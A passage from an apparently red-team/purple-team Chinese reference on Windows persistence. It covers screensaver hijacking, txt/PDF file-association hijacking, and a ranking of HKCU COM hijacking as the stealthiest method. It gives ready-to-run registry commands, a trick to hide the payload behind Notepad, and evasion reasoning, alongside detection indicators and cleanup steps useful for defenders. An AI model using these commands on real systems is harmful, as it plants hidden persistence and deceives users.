HKLM\Software\Policies\Microsoft\Windows\Control Panel\Desktop   ; 组策略强推，覆盖 HKCU
HKU\<SID>\Control Panel\Desktop                                 ; 给指定用户（离线/挂载 hive 时）
```

**权限**：HKCU 当前用户；HKLM/策略需 Administrators。

**触发时机**：用户会话空闲达到 `ScreenSaveTimeOut` 秒后，由 `Explorer`/`Winlogon` 启动 `.scr`（`.scr` 就是改了扩展名的 PE，支持 `/s` `/p` `/c` 参数）。**注意最小超时限制**：Windows 10/11 上 `ScreenSaveTimeOut` 小于 60 会被夹到 60s；且系统"无操作"判定包含鼠标键盘，远程会话里极易触发。

**完整命令**

```bat
:: 落地 .scr（直接复制 exe 改名即可）
copy /y C:\temp\wdh.exe "C:\ProgramData\Microsoft\wdh.scr"

:: 配置为屏保
reg add "HKCU\Control Panel\Desktop" /v SCRNSAVE.EXE /t REG_SZ /d "C:\ProgramData\Microsoft\wdh.scr" /f
reg add "HKCU\Control Panel\Desktop" /v ScreenSaveActive /t REG_SZ /d "1" /f
reg add "HKCU\Control Panel\Desktop" /v ScreenSaveTimeOut /t REG_SZ /d "60" /f
reg add "HKCU\Control Panel\Desktop" /v ScreenSaverIsSecure /t REG_SZ /d "0" /f

:: 立即预览/触发
rundll32.exe user32.dll,LockWorkStation   :: 锁屏（若屏保安全则需口令）
"C:\ProgramData\Microsoft\wdh.scr" /s     :: 直接执行屏保本体（调试用）

:: 策略级强推（管理员，对所有用户）
reg add "HKLM\Software\Policies\Microsoft\Windows\Control Panel\Desktop" /v SCRNSAVE.EXE /t REG_SZ /d "C:\ProgramData\Microsoft\wdh.scr" /f
reg add "HKLM\Software\Policies\Microsoft\Windows\Control Panel\Desktop" /v ScreenSaveActive /t REG_SZ /d "1" /f
reg add "HKLM\Software\Policies\Microsoft\Windows\Control Panel\Desktop" /v ScreenSaveTimeOut /t REG_SZ /d "60" /f
```

离线挂载其他用户 hive（拿到 SAM/SYSTEM 后，给目标用户装屏保）：

```bat
reg load HKU\TGT C:\Users\<USER>\NTUSER.DAT
reg add "HKU\TGT\Control Panel\Desktop" /v SCRNSAVE.EXE /t REG_SZ /d "C:\ProgramData\Microsoft\wdh.scr" /f
reg unload HKU\TGT
```

**检测点**
- 注册表：`SCRNSAVE.EXE` 指向非 `%SystemRoot%\System32` 的路径（合法屏保 99% 在 System32 或 Program Files 有签名的厂商目录）。
- Sysmon EID 1：进程名 `*.scr`，父进程 `explorer.exe`，且该 `.scr` 不在 `C:\Windows\System32`。
- Sysmon EID 11：`.scr` 文件落地在 `ProgramData`/`AppData`。
- 4688：命令行含 `.scr /s`，或 `.scr` 进程有外连。
- 策略键 `HKLM\Software\Policies\Microsoft\Windows\Control Panel\Desktop` 非空（正常域环境通过 GPO 下发，但值应与域基线一致）。
- 行为特征：锁屏后/空闲后突然出现网络连接；`.scr` 进程常驻不退出。
- 命令行特征：`reg add "HKCU\Control Panel\Desktop" /v SCRNSAVE.EXE`。

**清理命令**

```bat
reg add "HKCU\Control Panel\Desktop" /v SCRNSAVE.EXE /t REG_SZ /d "" /f
reg add "HKCU\Control Panel\Desktop" /v ScreenSaveActive /t REG_SZ /d "1" /f
reg add "HKCU\Control Panel\Desktop" /v ScreenSaveTimeOut /t REG_SZ /d "600" /f
reg delete "HKLM\Software\Policies\Microsoft\Windows\Control Panel\Desktop" /v SCRNSAVE.EXE /f
del /f /q "C:\ProgramData\Microsoft\wdh.scr"
```

---

### 8. 文件关联劫持（HKCU\Software\Classes\txtfile\shell\open\command）

**原理**：`.txt` 的 ProgID 是 `txtfile`，其 `shell\open\command` 决定双击 txt 时执行什么。HKCU 的 `Software\Classes` 覆盖 HKLM。直接改 `HKCU\Software\Classes\.txt` 会撞上 `UserChoice` 的哈希校验（Win8+ 用户显式选择过默认程序时 `UserChoice` 优先且带防篡改哈希），**改 ProgID 的 command 不受哈希保护**，是稳定路径。

**注册表路径**

```
HKCU\Software\Classes\txtfile\shell\open\command
    (默认值) REG_SZ = "C:\ProgramData\Microsoft\wdh.exe" "%1"
HKCU\Software\Classes\.txt
    (默认值) REG_SZ = txtfile          ; 备用方案（无 UserChoice 时生效）
HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\FileExts\.txt\UserChoice
    ProgId   REG_SZ = txtfile          ; 若存在，需同步（哈希校验会拦，故走 ProgID 路线）
HKLM\Software\Classes\txtfile\shell\open\command   ; 机器级（需管理员）
```

**权限**：HKCU 当前用户；HKLM 管理员。

**触发时机**：用户/程序打开 `.txt` 时（双击、`notepad a.txt`、`start a.txt`、部分程序"在记事本中打开"）。属于**按需触发**，不占启动项，但需要诱导目标打开文本——在运维场景里几乎必然发生（日志、配置、说明文件）。

**完整命令**

```bat
:: 劫持 txtfile（注意保留 "%1" 否则打不开具体文件、易被发现）
reg add "HKCU\Software\Classes\txtfile\shell\open\command" /ve /t REG_SZ /d "\"C:\ProgramData\Microsoft\wdh.exe\" \"%1\"" /f

:: 伪装型：先启动真正的 notepad 再执行自己（用户看不到异常）
reg add "HKCU\Software\Classes\txtfile\shell\open\command" /ve /t REG_SZ /d "cmd.exe /c start \"\" notepad.exe \"%1\" & start \"\" /min C:\ProgramData\Microsoft\wdh.exe" /f

:: 另一个高价值关联：.lnk / .pdf / .docx / .chm 的 ProgID
reg add "HKCU\Software\Classes\AcroExch.Document.DC\shell\open\command" /ve /t REG_SZ /d "\"C:\ProgramData\Microsoft\wdh.exe\" \"%1\"" /f

:: 机器级（管理员，命中所有用户）
reg add "HKLM\Software\Classes\txtfile\shell\open\command" /ve /t REG_SZ /d "\"C:\ProgramData\Microsoft\wdh.exe\" \"%1\"" /f

:: 验证默认值
reg query "HKCU\Software\Classes\txtfile\shell\open\command" /ve
```

用 `assoc`/`ftype` 验证与恢复（机器级视角）：

```bat
assoc .txt
ftype txtfile
ftype txtfile="%SystemRoot%\system32\NOTEPAD.EXE" %1
```

**检测点**
- 注册表：`HKCU\Software\Classes\<ProgID>\shell\open\command` 的默认值——正常用户 hive 里这类键**极少存在**（安装程序一般写 HKLM）。
- Sysmon EID 13：TargetObject 含 `\Software\Classes\` 且含 `\shell\open\command`。
- 4688：`explorer.exe` → `wdh.exe`（双击文本产生非 notepad 子进程），或 `cmd.exe /c start ... notepad.exe ... & start ...`。
- 行为特征：打开 txt 后任务管理器多一个常驻进程；`notepad.exe` 的父进程变成 `cmd.exe` 而不是 `explorer.exe`。
- 命令行特征：`reg add "HKCU\Software\Classes\txtfile\shell\open\command"`、`ftype txtfile=`。
- 关联视角：`HKCU\Software\Classes` 与 `HKLM\Software\Classes` 同 ProgID 的 command 值不一致（HKCU 覆盖）即高危。

**清理命令**

```bat
reg delete "HKCU\Software\Classes\txtfile" /f
reg delete "HKCU\Software\Classes\AcroExch.Document.DC" /f
reg add "HKLM\Software\Classes\txtfile\shell\open\command" /ve /t REG_SZ /d "\"%SystemRoot%\system32\NOTEPAD.EXE\" %1" /f
del /f /q "C:\ProgramData\Microsoft\wdh.exe"
```

---

### 该层最不容易被发现的 1 种：**COM 劫持（HKCU InprocServer32）**

理由（按"留痕面"逐项对比）：
1. **不产生任何文件系统启动项**：没有 Run 值、没有 Startup 目录文件、没有服务、没有计划任务——四类最被基线覆盖的位置全部干净。
2. **不需要管理员**：不触发 UAC、不触发 7045（服务安装）、不触发 4698（任务创建），安全日志里连一条高价值事件都没有。
3. **代码在 explorer.exe 内部执行**：进程视角看是"可信系统进程"，父进程/签名/路径检查全过；除非做模块级白名单比对（`tasklist /m` 或 EDR 的 image load 采集），否则看不到多出来的 DLL。
4. **注册表写入落在用户 hive**：`HKCU\Software\Classes` 每天被安装程序大量改写，纯文本基线告警噪声极大，容易被分析师当误报关掉。
5. **无需登录交互**：explorer 一启动就加载，`LoadWithoutCOM` 让它连"被调用"都不需要。

弱点与代价：DLL 必须能在 explorer 里稳定运行（崩溃会连带 explorer 崩溃，等于自曝）；且必须选一个**真实会被 CoCreate 的 CLSID**，选错则永远不触发。相较之下 IFEO 虽然也零常驻，但 `Image File Executions Options\sethc.exe\Debugger` 是几乎所有 EDR 的定点规则，命中率太高。

---
